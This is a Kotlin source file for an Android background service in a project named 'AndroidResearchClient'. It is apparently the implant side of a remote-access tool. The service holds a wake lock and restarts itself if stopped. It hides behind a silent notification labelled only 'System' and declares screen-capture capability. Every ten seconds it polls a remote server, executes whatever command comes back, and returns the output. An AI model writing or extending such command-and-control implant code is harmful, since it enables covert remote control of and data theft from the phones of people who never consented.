package com.security.AndroidResearchClient.client.service

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.util.Log
import com.security.AndroidResearchClient.client.command.CommandExecutor
import com.security.AndroidResearchClient.client.network.CommandClient
import org.json.JSONObject

class CommandService : Service() {

    @Volatile
    private var isRunning = false
    private var pollThread: Thread? = null
    private var wakeLock: PowerManager.WakeLock? = null

    companion object {
        const val CHANNEL_ID = "sys_channel"
        const val NOTIFICATION_ID = 1
        const val POLL_INTERVAL = 10_000L // 10 seconds
        const val TAG = "SYS_SERVICE"
    }

    override fun onCreate() {
        super.onCreate()
        acquireWakeLock()
        createNotificationChannel()
        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            startForeground(
                NOTIFICATION_ID,
                notification,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                        or ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION
            )
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
        startPolling()
        Log.d(TAG, "Service created and polling started")
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun acquireWakeLock() {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(
            PowerManager.PARTIAL_WAKE_LOCK,
            "AndroidResearchClient::CommandService"
        ).apply {
            acquire()
        }
        Log.d(TAG, "WakeLock acquired")
    }

    private fun createNotificationChannel() {
        val channel = NotificationChannel(
            CHANNEL_ID,
            "System",
            NotificationManager.IMPORTANCE_LOW
        ).apply {
            description = "System service"
            setShowBadge(false)
            setSound(null, null)
            enableVibration(false)
            enableLights(false)
        }
        val manager = getSystemService(NotificationManager::class.java)
        manager.createNotificationChannel(channel)
    }

    private fun buildNotification(): Notification {
        return Notification.Builder(this, CHANNEL_ID)
            .setContentTitle("System")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .build()
    }

    private fun startPolling() {
        if (isRunning) return
        isRunning = true
        pollThread = Thread {
            Log.d(TAG, "Poll thread started")
            while (isRunning) {
                try {
                    val response = CommandClient.getCommandSync(0)
                    if (response.isNotEmpty()) {
                        val json = JSONObject(response)
                        if (json.has("command")) {
                            val command = json.getString("command")
                            if (command != "none") {
                                val result = CommandExecutor.execute(command, applicationContext)
                                Log.d(TAG, "Executed: $command -> ${result.take(200)}")
                                // Send result back to server
                                CommandClient.sendResultSync(0, command, result)
                            }
                        }
                    }
                } catch (e: Exception) {
                    Log.e(TAG, "Poll error: ${e.javaClass.simpleName}: ${e.message}")
                }
                try {
                    Thread.sleep(POLL_INTERVAL)
                } catch (_: InterruptedException) {
                    break
                }
            }
        }.apply {
            start()
        }
    }

    override fun onDestroy() {
        isRunning = false
        pollThread?.interrupt()
        wakeLock?.let {
            if (it.isHeld) it.release()
        }
        Log.d(TAG, "Service destroyed")
        super.onDestroy()
    }
}
